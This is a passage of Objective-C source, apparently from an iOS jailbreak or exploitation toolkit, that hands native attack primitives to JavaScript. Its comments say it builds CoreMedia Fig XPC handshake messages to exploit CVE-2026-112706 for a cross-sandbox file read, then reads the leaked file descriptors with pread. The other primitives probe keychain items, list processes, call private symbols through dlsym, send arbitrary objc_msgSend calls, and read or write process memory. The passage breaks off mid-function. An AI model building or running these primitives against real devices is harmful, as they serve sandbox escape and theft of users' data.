    if (![msg isKindOfClass:[NSDictionary class]]) return @{@"err": @"msg-not-dict"};
    id v = xpcConnGet(h);
    if (!v) return @{@"err": @"bad-handle"};
    xpc_connection_t c = (xpc_connection_t)v;
    xpc_object_t m = xpc_dictionary_create(NULL, NULL, 0);
    for (NSString *k in msg) xpc_dictionary_set_value(m, [k UTF8String], xpcFromObj(msg[k]));
    if (timeoutSec <= 0) {
        xpc_connection_send_message(c, m);
        return @{@"sent": @YES};
    }
    __block id reply = nil;
    __block NSDictionary *fds = @{};
    __block NSString *errDesc = nil;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    xpc_connection_send_message_with_reply(c, m, dispatch_get_global_queue(QOS_CLASS_DEFAULT, 0), ^(xpc_object_t r) {
        // ★ V2.4.32：XPC 错误对象的描述。xpcToObj 对 ERROR 只给 "<error>"（类型名），
        //   真正的拒因（描述串）在这里捞出来 —— 否则只能猜服务端到底说了什么。
        if (xpc_get_type(r) == XPC_TYPE_ERROR) {
            const char *d = xpc_dictionary_get_string(r, XPC_ERROR_KEY_DESCRIPTION);
            if (d) errDesc = [NSString stringWithUTF8String:d];
        }
        // raw reply 在回调存活期内先抽 fd，再做整体序列化（避免 xpcToObj 把 FD 变成占位串）
        if (fdKeys && [fdKeys isKindOfClass:[NSArray class]] && [fdKeys count] && xpc_get_type(r) == XPC_TYPE_DICTIONARY) {
            NSMutableDictionary *mf = [NSMutableDictionary dictionary];
            for (id kk in fdKeys) {
                if (![kk isKindOfClass:[NSString class]]) continue;
                int fd = xpc_dictionary_dup_fd(r, [kk UTF8String]);
                mf[kk] = @(fd); // -1 = 该 key 无 FD 或抽取失败
            }
            fds = [mf copy];
        }
        reply = xpcToObj(r, 0);
        dispatch_semaphore_signal(sem);
    });
    dispatch_time_t t = dispatch_time(DISPATCH_TIME_NOW, (int64_t)(timeoutSec * NSEC_PER_SEC));
    if (dispatch_semaphore_wait(sem, t) != 0) return @{@"err": @"timeout"};
    NSMutableDictionary *outd = [NSMutableDictionary dictionary];
    outd[@"reply"] = reply ?: @{};
    outd[@"fds"] = fds;
    if (errDesc) outd[@"errDesc"] = errDesc; // 服务端错误描述（只在 ERROR 回包时出现）
    return outd;
}

// ★ V2.4.32：把「托管的 raw xpc 对象」当作整条消息发出去。
//   为什么必须有它：Fig 握手产物（FigXPCCreateBasicMessage / ...CreateRecipient2）本身就是一个
//   xpc dict，里面塞着 XPC endpoint 对象 —— 这种消息用 JSON 表达不出来（{"__raw":…} 注入只能
//   填「值」，会多包一层 {"__raw": <FigMsg>}，形状与服务端期望不符）。
//   护栏：只接受托管表内的指针（xpcRawIsRegistered），杜绝"JS 传野指针 → xpc retain 野指针 → 崩"。
//   回包处理与 xpcSendMsgFd 一致：抽 fd + 带出服务端错误描述。
static NSDictionary *xpcSendObjNative(long h, id ptrV, double timeoutSec, id fdKeysV) {
    if (![ptrV isKindOfClass:[NSString class]]) return @{@"err": @"ptr-required"};
    uintptr_t p = objcHexToPtr(ptrV);
    if (!p) return @{@"err": @"bad-ptr"};
    if (!xpcRawIsRegistered(p)) return @{@"err": @"not-managed-ptr"};
    id v = xpcConnGet(h);
    if (!v) return @{@"err": @"bad-handle"};
    xpc_connection_t c = (xpc_connection_t)v;
    NSArray *fdKeys = [fdKeysV isKindOfClass:[NSArray class]] ? (NSArray *)fdKeysV : nil;
    if (timeoutSec <= 0) {
        xpc_connection_send_message(c, (__bridge xpc_object_t)(void *)p);
        return @{@"sent": @YES};
    }
    __block id reply = nil;
    __block NSDictionary *fds = @{};
    __block NSString *errDesc = nil;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    xpc_connection_send_message_with_reply(c, (__bridge xpc_object_t)(void *)p,
        dispatch_get_global_queue(QOS_CLASS_DEFAULT, 0), ^(xpc_object_t r) {
        if (xpc_get_type(r) == XPC_TYPE_ERROR) {
            const char *d = xpc_dictionary_get_string(r, XPC_ERROR_KEY_DESCRIPTION);
            if (d) errDesc = [NSString stringWithUTF8String:d];
        }
        if (fdKeys.count && xpc_get_type(r) == XPC_TYPE_DICTIONARY) {
            NSMutableDictionary *mf = [NSMutableDictionary dictionary];
            for (id kk in fdKeys) {
                if (![kk isKindOfClass:[NSString class]]) continue;
                mf[kk] = @(xpc_dictionary_dup_fd(r, [kk UTF8String]));
            }
            fds = [mf copy];
        }
        reply = xpcToObj(r, 0);
        dispatch_semaphore_signal(sem);
    });
    dispatch_time_t t = dispatch_time(DISPATCH_TIME_NOW, (int64_t)(timeoutSec * NSEC_PER_SEC));
    if (dispatch_semaphore_wait(sem, t) != 0) return @{@"err": @"timeout"};
    NSMutableDictionary *outd = [NSMutableDictionary dictionary];
    outd[@"reply"] = reply ?: @{};
    outd[@"fds"] = fds;
    if (errDesc) outd[@"errDesc"] = errDesc;
    return outd;
}

// 只读分块读：对 dup_fd 得到的 fd 做 pread，返回 base64（CVE 跨沙盒读落地）。
// 只给读：pread 不改文件、不改任何状态；offset/len 由调用方控制，最大 16MB 防内存炸。
static NSDictionary *fdPreadNative(int fd, long long offset, long long len) {
    if (fd < 0) return @{@"err": @"bad-fd"};
    if (len <= 0 || len > 16*1024*1024) return @{@"err": @"bad-len"};
    void *buf = malloc((size_t)len);
    if (!buf) return @{@"err": @"oom"};
    ssize_t n = pread(fd, buf, (size_t)len, (off_t)offset);
    if (n < 0) { free(buf); return @{@"err": @"pread-failed", @"errno": @(errno)}; }
    NSData *d = [NSData dataWithBytes:buf length:(NSUInteger)n];
    free(buf);
    return @{@"ok": @YES, @"len": @(n), @"b64": [d base64EncodedStringWithOptions:0]};
}

// ---- V2.4.32 CoreMedia Fig* 桥（协议构造下沉到桥侧，JS 不碰指针）----
// 背景：CVE-2026-112706 的 Fig 握手消息里带 XPC endpoint / CFURL，扁平 dict 装不下，
//   必须让 JS 能把「真的 xpc 对象」塞进消息（raw 注入）。但 raw 注入必须限死在
//   桥侧托管对象上（护栏见 g_xpcRawReg），所以 Fig 消息的构造一并下沉到桥里：
//   JS 调高层原语拿 hex 指针 → 指针自动进托管表 → 之后才能被 {"__raw":…} 引用。
// 符号与签名（真机 dump + 离线 capstone 定论）：
//   int  FigXPCCreateBasicMessage(int32 op, void *objectID, xpc_object_t *out)
//        ※ op 必须非 0：op=0 会走错误路径 → *out 保持 0 → 后续解引用坏指针 → SIGBUS
//   void FigXPCMessageSetCFURL(xpc_object msg, const char *key, CFURLRef url)
//   void FigMemoryOriginBeginEstablishingMemoryRecipientByFillingInXPCMessage1(xpc_object msg)
//        ※ 离线反汇编确认只吃 1 个 msg：内部生成 endpoint+token 并写进
//          "MemoryOriginEndpoint" / "MemoryOriginServerToken" 两个键
//   void FigMemoryRecipientCreateWithXPCMessage1AndUpdateXPCMessage2(x0,x1,x2,x3)
//        ※ Swift 泛型（带 metadata/witness 调用），4 参语义未静态钉死 ⇒ 按透传暴露；
//          指针类实参必须是托管对象或 0，小整数当标量放行，由真机探针收敛
static void *g_figLib = NULL;
static uintptr_t g_figCreateBasic = 0, g_figSetCFURL = 0, g_figBeginEstab = 0, g_figCreateRecip = 0;
static int g_figReady = 0;
static pthread_mutex_t g_figLock = PTHREAD_MUTEX_INITIALIZER;

static BOOL figSymbolsReady(void) {
    pthread_mutex_lock(&g_figLock);
    if (!g_figReady) {
        void *h = dlopen("/System/Library/Frameworks/CoreMedia.framework/CoreMedia", RTLD_LAZY);
        if (h) {
            g_figLib = h;
            g_figCreateBasic = (uintptr_t)dlsym(h, "FigXPCCreateBasicMessage");
            g_figSetCFURL    = (uintptr_t)dlsym(h, "FigXPCMessageSetCFURL");
            g_figBeginEstab  = (uintptr_t)dlsym(h, "FigMemoryOriginBeginEstablishingMemoryRecipientByFillingInXPCMessage1");
            g_figCreateRecip = (uintptr_t)dlsym(h, "FigMemoryRecipientCreateWithXPCMessage1AndUpdateXPCMessage2");
            if (g_figCreateBasic) g_figReady = 1; // 只有拿到核心符号才标记就绪（失败可重试）
        }
    }
    BOOL ok = (g_figCreateBasic != 0);
    pthread_mutex_unlock(&g_figLock);
    return ok;
}

// 建一条 Fig 基础消息：FigXPCCreateBasicMessage(op, NULL, &out)
// op 必填且非 0；产出指针自动登记进托管表（raw 注入的前提）
static NSDictionary *xpcFigCreateMessageNative(id opV) {
    if (!figSymbolsReady()) return @{@"err": @"fig-symbols-missing"};
    if (![opV isKindOfClass:[NSNumber class]]) return @{@"err": @"op-required"};
    int32_t op = (int32_t)[(NSNumber *)opV intValue];
    if (op == 0) return @{@"err": @"op-must-be-nonzero"};
    void *outp = NULL;
    // ★ 用 void** 承接 out（ABI 与 xpc_object_t* 相同），避免 ARC 下 ObjC 指针强转限制
    int ret = ((int (*)(int32_t, void *, void **))g_figCreateBasic)(op, NULL, &outp);
    if (ret != 0 || !outp) return @{@"err": @"create-failed", @"ret": @(ret)};
    // ★ 所有权移交 ARC（函数返 +1）→ 再存入托管表（字典强引用）保活；
    //   否则函数一返回对象就被 ARC 释放，托管指针悬垂。
    id keep = (__bridge_transfer id)outp;
    if (!xpcRawRegister((uintptr_t)outp, keep)) return @{@"err": @"raw-reg-full"};
    return @{@"ok": @YES, @"ptr": objcHexFromPtr((uintptr_t)outp), @"ret": @(ret)};
}

// 给托管消息挂一个 CFURL：FigXPCMessageSetCFURL(msg, key, url)
static NSDictionary *xpcFigSetCFURLNative(id msgV, id keyV, id pathV) {
    if (!figSymbolsReady() || !g_figSetCFURL) return @{@"err": @"fig-symbols-missing"};
    if (![msgV isKindOfClass:[NSString class]]) return @{@"err": @"msg-ptr-required"};
    uintptr_t p = objcHexToPtr(msgV);
    if (!p || !xpcRawIsRegistered(p)) return @{@"err": @"not-managed-ptr"};
    if (![keyV isKindOfClass:[NSString class]] || ![(NSString *)keyV length]) return @{@"err": @"key-required"};
    if (![pathV isKindOfClass:[NSString class]] || ![(NSString *)pathV length]) return @{@"err": @"path-required"};
    NSString *ps = (NSString *)pathV;
    // 用 NSURL 造 URL 再 __bridge 借给 CFURLRef：ARC 管 NSURL 生命周期，
    // 避免手动 CFRelease 与 ARC 重复释放（CFURLRef 与 NSURL 是 toll-free bridged）
    NSURL *nu = ([ps hasPrefix:@"file:"] || [ps containsString:@"://"])
        ? [NSURL URLWithString:ps] : [NSURL fileURLWithPath:ps];
    if (!nu) return @{@"err": @"url-create-failed"};
    CFURLRef url = (__bridge CFURLRef)nu;
    ((void (*)(uintptr_t, const char *, CFURLRef))g_figSetCFURL)((uintptr_t)p, [(NSString *)keyV UTF8String], url);
    return @{@"ok": @YES};
}

// 建 MemoryOrigin：内部生成 endpoint+token，写进 msg 的
// "MemoryOriginEndpoint" / "MemoryOriginServerToken"（离线反汇编确认只吃 1 个 msg）
static NSDictionary *xpcFigBeginEstablishingNative(id msgV) {
    if (!figSymbolsReady() || !g_figBeginEstab) return @{@"err": @"fig-symbols-missing"};
    if (![msgV isKindOfClass:[NSString class]]) return @{@"err": @"msg-ptr-required"};
    uintptr_t p = objcHexToPtr(msgV);
    if (!p || !xpcRawIsRegistered(p)) return @{@"err": @"not-managed-ptr"};
    // ★ 该函数实际返回 endpoint 对象（在 x0），用 uintptr_t 承接避免 ARC 指针强转限制
    uintptr_t ret = ((uintptr_t (*)(uintptr_t))g_figBeginEstab)((uintptr_t)p);
    return @{@"ok": @YES, @"ret": @((unsigned long long)ret)};
}

// FigMemoryRecipientCreateWithXPCMessage1AndUpdateXPCMessage2(x0,x1,x2,x3)：4 参透传
// ★ V2.4.32 修：原实现把返回值整个丢掉 → 探针拿不到 msg2（Ry-JB 的 a2 探针是从 out 缓冲读 msg2 的），
//   等于这个原语不可用。现在两种可能签名都兼容：
//     (a) msg2 走返回寄存器 x0 → 取返回值；
//     (b) msg2 走 out 参数（x1 指向 8 字节槽）→ 桥侧自带 scratch 缓冲并回读。
//   取回后登记进托管表（+1 所有权移交 ARC 保活），探针即可把它当整条消息发出去（配合 xpcSendObj）。
//   注意：Create* 族按 ObjC 命名约定返回 +1，故用 __bridge_transfer 接管所有权。
static NSDictionary *xpcFigCreateRecipientNative(id a0, id a1, id a2, id a3) {
    if (!figSymbolsReady() || !g_figCreateRecip) return @{@"err": @"fig-symbols-missing"};
    id av[4] = {a0, a1, a2, a3};
    uintptr_t v[4];
    for (int i = 0; i < 4; i++) {
        v[i] = [av[i] isKindOfClass:[NSString class]] ? objcHexToPtr(av[i]) : 0;
        if (v[i] >= 0x1000 && !xpcRawIsRegistered(v[i]))
            return @{@"err": @"not-managed-ptr", @"arg": @(i)};
    }
    if (!v[0]) return @{@"err": @"msg1-required"};
    // 桥侧 scratch：调用方没给 x1（out 槽）时我们自备一个 8 字节槽，兼容 out 参数签名
    void *sp = NULL;
    if (v[1] == 0) {
        sp = calloc(1, sizeof(uintptr_t));
        if (!sp) return @{@"err": @"oom"};
        v[1] = (uintptr_t)sp;
    }
    uintptr_t ret = ((uintptr_t (*)(uintptr_t, uintptr_t, uintptr_t, uintptr_t))g_figCreateRecip)(v[0], v[1], v[2], v[3]);
    uintptr_t msg2 = ret ? ret : (sp ? (uintptr_t)(*(uintptr_t *)sp) : 0);
    if (sp) free(sp);
    if (!msg2) return @{@"ok": @YES, @"ptr": @""}; // 签名还没摸清：没拿到 msg2，把结果如实回给探针
    id keep = (__bridge_transfer id)(void *)msg2;
    if (!xpcRawRegister(msg2, keep)) return @{@"err": @"raw-reg-full", @"ptr": objcHexFromPtr(msg2)};
    return @{@"ok": @YES, @"ptr": objcHexFromPtr(msg2), @"ret": @((unsigned long long)ret)};
}

// 释放托管指针登记（只清白名单，不释放对象本身）——防注册表泄漏
static NSDictionary *xpcRawReleaseNative(id ptrV) {
    if (![ptrV isKindOfClass:[NSString class]]) return @{@"err": @"ptr-required"};
    uintptr_t p = objcHexToPtr(ptrV);
    return @{@"ok": @YES, @"removed": @(xpcRawUnregister(p))};
}

// bootstrap_look_up 原始版: 回传 kr + port 名(uint32 句柄)，供探针比对服务可达性与句柄分配
static NSDictionary *machLookUpNative(NSString *svc) {
    mach_port_t bp = MACH_PORT_NULL;
    task_get_bootstrap_port(mach_task_self(), &bp);
    mach_port_t sp = MACH_PORT_NULL;
    kern_return_t kr = bootstrap_look_up(bp, [svc UTF8String], &sp);
    if (kr != BOOTSTRAP_SUCCESS) return @{@"kr": @((long)kr), @"port": @0};
    return @{@"kr": @(0), @"port": @((unsigned long long)sp)};
}

// dlopen 私有框架: path 如 /System/Library/PrivateFrameworks/Foo.framework/Foo
static NSDictionary *dlopenFWNative(NSString *path, int mode) {
    void *h = dlopen([path UTF8String], mode > 0 ? mode : RTLD_LAZY);
    if (!h) { const char *e = dlerror(); return @{@"err": e ? [NSString stringWithUTF8String:e] : @"dlopen-failed"}; }
    return @{@"h": @((unsigned long long)(uintptr_t)h)};
}

// dlsym 符号解析: handle=0 时用 RTLD_DEFAULT(全镜像搜索)；addr 以 hex 回传(基址+slide 已含)
static NSDictionary *dlsymAddrNative(uint64_t handle, NSString *name) {
    void *h = handle ? (void *)(uintptr_t)handle : RTLD_DEFAULT;
    void *p = dlsym(h, [name UTF8String]);
    if (!p) { const char *e = dlerror(); return @{@"err": e ? [NSString stringWithUTF8String:e] : @"not-found"}; }
    return @{@"addr": [NSString stringWithFormat:@"0x%016llx", (unsigned long long)(uintptr_t)p]};
}

// sandbox_check: 苹果语义模糊(不同文档/版本对返回值解释不一)，回传原始返回值+errno，不解读
extern int sandbox_check(pid_t pid, const char *operation, ...);
static NSDictionary *sandboxCheckNative(NSString *op) {
    errno = 0;
    int r = sandbox_check(getpid(), [op UTF8String]);
    return @{@"ret": @(r), @"errno": @(errno)};
}

// 钥匙串探针: SecItemCopyMatching 只查不取(不弹框不触发用户交互)，status 原样回传
// 0=存在且可访问, -25300=errSecItemNotFound, -34018=errSecMissingEntitlement, -25291=交互被禁
static NSDictionary *keychainProbeNative(NSString *cls, NSString *svc, NSString *acct) {
    NSDictionary *clsMap = @{@"genp": (__bridge NSString *)kSecClassGenericPassword,
                             @"inet": (__bridge NSString *)kSecClassInternetPassword,
                             @"cert": (__bridge NSString *)kSecClassCertificate,
                             @"keys": (__bridge NSString *)kSecClassKey,
                             @"idnt": (__bridge NSString *)kSecClassIdentity};
    id secClass = clsMap[cls ?: @"genp"];
    if (!secClass) return @{@"err": @"bad-class", @"known": @[@"genp", @"inet", @"cert", @"keys", @"idnt"]};
    NSMutableDictionary *q = [NSMutableDictionary dictionary];
    q[(__bridge id)kSecClass] = secClass;
    if (svc.length) q[(__bridge id)kSecAttrService] = svc;
    if (acct.length) q[(__bridge id)kSecAttrAccount] = acct;
    q[(__bridge id)kSecMatchLimit] = (__bridge id)kSecMatchLimitOne;
    q[(__bridge id)kSecReturnData] = @NO;
    q[(__bridge id)kSecReturnAttributes] = @NO;
    OSStatus st = SecItemCopyMatching((__bridge CFDictionaryRef)q, NULL);
    return @{@"status": @((long)st), @"exists": @(st == errSecSuccess),
             @"stHex": [NSString stringWithFormat:@"0x%08x", st]};
}

// 进程枚举: proc_listallpids 沙盒内多半 EPERM，错误本身即测量结果
extern int proc_listallpids(void *buffer, int buffersize);
static id procListPidsNative(void) {
    int n = proc_listallpids(NULL, 0);
    if (n <= 0) return @{@"err": @"proc_listallpids-failed", @"n": @(n)};
    if (n > 2048) n = 2048;
    pid_t *buf = (pid_t *)calloc((size_t)n, sizeof(pid_t));
    if (!buf) return @{@"err": @"oom"};
    int real = proc_listallpids(buf, n * (int)sizeof(pid_t));
    NSMutableArray *a = [NSMutableArray arrayWithCapacity:real > 0 ? (NSUInteger)real : 0];
    for (int i = 0; i < real; i++) [a addObject:@(buf[i])];
    free(buf);
    return @{@"n": @(real), @"pids": a};
}

// posix_spawn: 沙盒内多被拒(spawn 错误码原样回传)；成功则 waitpid 轮询到退出/超时
// 超时不 reap(留僵尸，进程表可见——本身就是信号)。timeoutMs 上限 30s
// ============================================================
//  V2.1 ObjC runtime 桥（2026-09-13）: objc_getClass / sel_registerName / objc_msgSend
//  设计: 一切对象以 0x 十六进制句柄在 JS 与原生间流动
//        (Class/SEL 永生无需句柄表; 普通对象由 ARC/autorelease 池持有)
//  args 规则: 字符串→自动包 NSString | 数字→uint64 位槽(BOOL/int/long 都按位传)
//             true/false→BOOL | {hex:"0x.."}→原始指针 | null/undefined→nil
//  限制: 只覆盖整型/指针寄存器返回(id/BOOL/long); float/struct 返回的方法不适用
//        (arm64 无 stret 顾虑, 但 x0 读出来的位当指针回传会错)
//  已知取舍: 经 msgSend 调 alloc/new/copy 族会泄漏 +1(ARC 视 msgSend 返回为 +0), 探针别滥创建
// ============================================================
static NSString *objcHexFromPtr(uintptr_t p) {
    return [NSString stringWithFormat:@"0x%016llx", (unsigned long long)p];
}
static uintptr_t objcHexToPtr(id v) {
    if ([v isKindOfClass:[NSString class]]) {
        unsigned long long r = 0;
        NSScanner *s = [NSScanner scannerWithString:v];
        [s scanHexLongLong:&r];
        return (uintptr_t)r;
    }
    if ([v isKindOfClass:[NSNumber class]]) return (uintptr_t)[v unsignedLongLongValue];
    return 0;
}

// ============================================================
//  V2.4.33 对象存活表 —— 修复"链式 objc_msgSend 第二次调用接收者悬垂"崩溃
//  ★ 根因（真机 SIGSEGV 回溯坐实）：JavaScriptCore 在每次 native block 返回时，会 drain
//    自己的**内部 autorelease pool**。objc_msgSend 返回的 autoreleased 对象（典型如
//    arrayWithObject: 造出的 NSArray）在"两次 objc_msgSend 调用之间"被释放；下一次拿它的
//    hex 当接收者去发消息 → 悬垂指针 → objc_msgSend 读 isa 当场 SIGSEGV。
//   现象对照：类对象 / tagged pointer 接收者永远正常（类不释放、tagged 非堆对象），
//            只有"上一调用返回的堆实例"当接收者才崩 → 完全吻合。
//  ★ 修法：把 objc_msgSend 返回的"真堆对象"retain 进全局存活表，eval 结束（RYExecStream）
//    统一释放。标量返回值（count/length/intValue…）和 tagged pointer 不 retain。
//  ★ 安全性：用与 objcDescNative 同源的 vm_read 16 字节可读性门禁判定"像堆对象"，
//    绝不把标量大整数误当对象 retain（那样会去解引用 isa 反而崩）。
// ============================================================
static NSMutableArray *g_objcLiveHandles = nil;
static inline void objcLiveHandleRetain(uintptr_t p) {
    if (p == 0) return;
    if ((p >> 47) != 0) return;            // 高位非零＝tagged pointer / 内核地址 → 非用户态堆对象
    if ((p & 0x7) != 0) return;            // 未 8 字节对齐 → 不是对象指针
    if (p < 0x1000ULL) return;             // 过低地址 → 不是对象
    // vm_read 探前 16 字节是否可读：不可读（标量大整数凑巧落在未映射区）就直接跳过，绝不 retain
    vm_offset_t probe = 0; mach_msg_type_number_t pc = 0;
    kern_return_t kr = vm_read(mach_task_self(), (mach_vm_address_t)p, 16, &probe, &pc);
    if (kr != KERN_SUCCESS) { if (probe) vm_deallocate(mach_task_self(), probe, (vm_size_t)pc); return; }
    if (probe) vm_deallocate(mach_task_self(), probe, (vm_size_t)pc);
    if (!g_objcLiveHandles) g_objcLiveHandles = [[NSMutableArray alloc] init];   // 不 autorelease：静态指针不能挂到会释放的对象
    [g_objcLiveHandles addObject:(__bridge id)(void *)p];   // 强引用：保活到 eval 结束
}
static inline void objcLiveHandleDrain(void) {
    if (g_objcLiveHandles) [g_objcLiveHandles removeAllObjects];  // 释放本轮 eval 所有保活对象
}

// ★ V2.6.6：callPtr 返回值保活专用——先剥 PAC 签名再走 objcLiveHandleRetain 的门禁。
//   背景：callPtr 把目标 cast 成 uintptr_t(*)(...) 调用，编译器视返回为标量、不做 PAC strip，
//   于是 CFStringCreateWithCString 等返回的 CF/ObjC 对象地址是**带签名**的（高位非零）。
//   而 objcLiveHandleRetain 的门禁 `p>>47 != 0` 会把这类地址当成 tagged/内核地址直接跳过，
//   保活失效 → 对象被 JSC drain → 下次 {hex:...} 传参命中野指针（帖子 #29 真因）。
//   objc_msgSendNative 返回值编译器已 strip，故原函数不改；这里只给 callPtr 多一步剥离。
static inline void objcLiveHandleRetainMaybeSigned(uintptr_t p) {
    if (!p || p == (uintptr_t)-1) return;
#if __has_feature(ptrauth_calls) && defined(__arm64e__)
    p = (uintptr_t)ptrauth_strip((void *)p, ptrauth_key_asia);   // 剥 A 键签名（对象返回常用键）
#endif
    objcLiveHandleRetain(p);   // 复用原有三道门禁 + vm_read 可读性探测
}

static NSString *objcGetClassNative(NSString *name) {
    if (![name isKindOfClass:[NSString class]] || !name.length) return @"0x0000000000000000";
    return objcHexFromPtr((uintptr_t)objc_getClass([name UTF8String]));
}

static NSString *objcSelNative(NSString *name) {
    if (![name isKindOfClass:[NSString class]] || !name.length) return @"0x0000000000000000";
    return objcHexFromPtr((uintptr_t)sel_registerName([name UTF8String]));
}

// 句柄 → description/原文: 回读 msgSend 结果的唯一手段(NSString 原文, 其他对象 description)
static NSString *objcDescNative(NSString *hex) {
    uintptr_t p = objcHexToPtr(hex);
    if (!p) return @"(nil)";
    // ★ 同源防护（2026-09-18）：objc_msgSend 如果把 **标量返回值**（count / length / BOOL…）
    //   一路传到 objcDesc，下面 `[o isKindOfClass:]` 就是在给非法地址发消息 → SIGSEGV。
    //   这里做最便宜的体检：8 字节对齐 + 高于用户空间起点（arm64 tagged pointer 仍会通过）。
    if ((p & 0x7) != 0 || p < 0x100000000ULL) {
        return [NSString stringWithFormat:
                @"[objcDesc] 0x%llx 不像对象指针（对齐/范围体检未过）——"
                @"该 selector 大概返回的是标量，别把它丢给 objcDesc",
                (unsigned long long)p];
    }
    @try {
        id o = (__bridge id)(void *)p;
        if (!o) return @"(nil)";
        if ([o isKindOfClass:[NSString class]]) return [NSString stringWithString:o];
        return [NSString stringWithFormat:@"%@", o];
    } @catch (NSException *e) {
        return [NSString stringWithFormat:@"[objcDesc exception] %@", e.reason];
    }
}

static NSString *objcMsgSendNative(id recvArg, NSString *selName, NSArray *args) {
    uintptr_t rp = objcHexToPtr(recvArg);
    if (!rp) return @"0x0000000000000000"; // nil recv → nil
    id recv = (__bridge id)(void *)rp;
    if (![selName isKindOfClass:[NSString class]] || !selName.length)
        return @"[objc_msgSend error] bad selector";
    SEL sel = [selName hasPrefix:@"0x"] ? (SEL)objcHexToPtr(selName)
                                        : sel_registerName([selName UTF8String]);
    if (!sel) return @"[objc_msgSend error] null selector";

    id objs[8] = {nil};
    unsigned long long nums[8] = {0};
    void *slots[8] = {0};
    int n = 0;
    for (id v in (args ?: @[])) {
        if (n >= 8) break;
        if (v == nil || [v isKindOfClass:[NSNull class]]) { slots[n] = NULL; }
        else if ([v isKindOfClass:[NSNumber class]]) {
            if (strcmp([v objCType], "c") == 0 || strcmp([v objCType], "B") == 0)
                nums[n] = (unsigned long long)([v boolValue] ? 1 : 0);
            else
                nums[n] = [v unsignedLongLongValue];
            slots[n] = (void *)nums[n]; // 位槽: 调用方按声明宽度读低位, 恰好正确
        }
        else if ([v isKindOfClass:[NSDictionary class]] && v[@"hex"]) {
            slots[n] = (void *)objcHexToPtr(v[@"hex"]);
        }
        else if ([v isKindOfClass:[NSString class]]) { objs[n] = v; slots[n] = (__bridge void *)objs[n]; }
        else { slots[n] = NULL; }
        n++;
    }
    @try {
        // 显式 arity 分发: 每档独立签名 cast, 不多传垃圾实参
        //
        // ★★ 严重崩溃根因（2026-09-18，由安全研究 AI 源码级定位）：
        //   这里原来写的是 `id ret = nil;`。ARC 下 `id` 是 **__strong**，所以每一条
        //     ret = ((id(*)(id,SEL))objc_msgSend)(...)      // ret 被赋值为"裸指针"
        //   都会插入 objc_retain()。当被调 selector **返回标量**（count / length /
        //   intValue / BOOL …）时，ret 拿到的是一个小整数（如 0x1f），
        //   objc_retain(0x1f) 就去解引用 0x1f → **SIGSEGV**（信号级，@try 抓不到）。
        //   这正是"lsAppList() 一次调用即崩""栈顶崩在 block 内、没有下层帧"的成因。
        //   修法：__unsafe_unretained（不参与 ARC 所有权）—— 指针原样透传，不再 retain。
        __unsafe_unretained id ret = nil;
        switch (n) {
            case 0: ret = ((id(*)(id, SEL))objc_msgSend)(recv, sel); break;
            case 1: ret = ((id(*)(id, SEL, void *))objc_msgSend)(recv, sel, slots[0]); break;
            case 2: ret = ((id(*)(id, SEL, void *, void *))objc_msgSend)(recv, sel, slots[0], slots[1]); break;
            case 3: ret = ((id(*)(id, SEL, void *, void *, void *))objc_msgSend)(recv, sel, slots[0], slots[1], slots[2]); break;
            case 4: ret = ((id(*)(id, SEL, void *, void *, void *, void *))objc_msgSend)(recv, sel, slots[0], slots[1], slots[2], slots[3]); break;
            case 5: ret = ((id(*)(id, SEL, void *, void *, void *, void *, void *))objc_msgSend)(recv, sel, slots[0], slots[1], slots[2], slots[3], slots[4]); break;
            case 6: ret = ((id(*)(id, SEL, void *, void *, void *, void *, void *, void *))objc_msgSend)(recv, sel, slots[0], slots[1], slots[2], slots[3], slots[4], slots[5]); break;
            default: ret = ((id(*)(id, SEL, void *, void *, void *, void *, void *, void *, void *))objc_msgSend)(recv, sel, slots[0], slots[1], slots[2], slots[3], slots[4], slots[5], slots[6]); break;
        }
        objcLiveHandleRetain((uintptr_t)ret);   // V2.4.33：保活返回的堆对象，防下次调用当接收者时悬垂
        return objcHexFromPtr((uintptr_t)ret);
    } @catch (NSException *e) {
        return [NSString stringWithFormat:@"[objc_msgSend exception] %@", e.reason];
    }
}

// ============================================================
//  V2.2 读映射内存桥（memRead）：从本任务地址空间读 len 字节，safe via vm_read
//   用途：objc_msgSend 返回指针(句柄)后，可跟 memRead 把那块内存 dump 出来
//         （对象 isa/ivars、C 结构体、映射区）。越界/未映射返回 kr 错误，不崩。
//   限制：len 上限 64KB；只对本进程地址空间有效（沙盒内即 App 自身映射）。
// ============================================================
static NSString *memReadNative(NSString *hex, NSNumber *lenN) {
    uintptr_t addr = objcHexToPtr(hex);
    if (!addr) return @"[memRead error] null address";
    mach_vm_size_t len = (mach_vm_size_t)[lenN unsignedLongLongValue];
    if (len == 0 || len > 65536) return @"[memRead error] len must be 1..65536";
    vm_offset_t data = 0; mach_msg_type_number_t count = 0;
    kern_return_t kr = vm_read(mach_task_self(), (mach_vm_address_t)addr, len, &data, &count);
    if (kr != KERN_SUCCESS) return [NSString stringWithFormat:@"[memRead error] vm_read kr=%d", (int)kr];
    NSMutableString *out = [NSMutableString stringWithCapacity:count * 2];
    const unsigned char *p = (const unsigned char *)(uintptr_t)data;
    for (mach_msg_type_number_t i = 0; i < count; i++) [out appendFormat:@"%02x", p[i]];
    vm_deallocate(mach_task_self(), data, count);
    return out;
}

// ============================================================
//  V2.4.12 写内存桥（memWrite）：向本任务地址空间写二进制（vm_write，就地覆盖）
//   用途：mach_msg 构造 / 结构体打补丁——callPtr 前把消息体写进缓冲区（测试清单 #2 硬前提）
//   data 三种形态：① hex 串（偶数长度，可含空格/0x 前缀）② "b64:…" 前缀 ③ {b64:"…"} 字典
//   安全：kr 干净返回（未映射=2 / 页只读=4），不崩；只对可写页生效（__TEXT 改不了，
//         要改代码页请走 vm_protect 路线）；上限 64KB，与 memRead 对称。
// ============================================================
static NSString *memWriteNative(NSString *addrHex, id data) {
    uintptr_t addr = objcHexToPtr(addrHex);
    if (!addr) return @"[memWrite error] null address (addrHex 形如 0x...)  |  签名: memWrite(addrHex, data)  |  查参数: primHelp(\"memWrite\")";
    NSData *bytes = nil;
    if ([data isKindOfClass:[NSDictionary class]]) {
        NSString *b64 = [(NSDictionary *)data objectForKey:@"b64"];
        if (![b64 isKindOfClass:[NSString class]])
            return @"[memWrite error] {b64:...} 形态缺 b64 字符串字段";
        bytes = [[NSData alloc] initWithBase64EncodedString:b64 options:0];
    } else if ([data isKindOfClass:[NSString class]]) {
        NSString *sv = (NSString *)data;
        if ([sv hasPrefix:@"b64:"]) {
            bytes = [[NSData alloc] initWithBase64EncodedString:[sv substringFromIndex:4] options:0];
        } else {
            NSString *clean = [[[sv stringByReplacingOccurrencesOfString:@" " withString:@""]
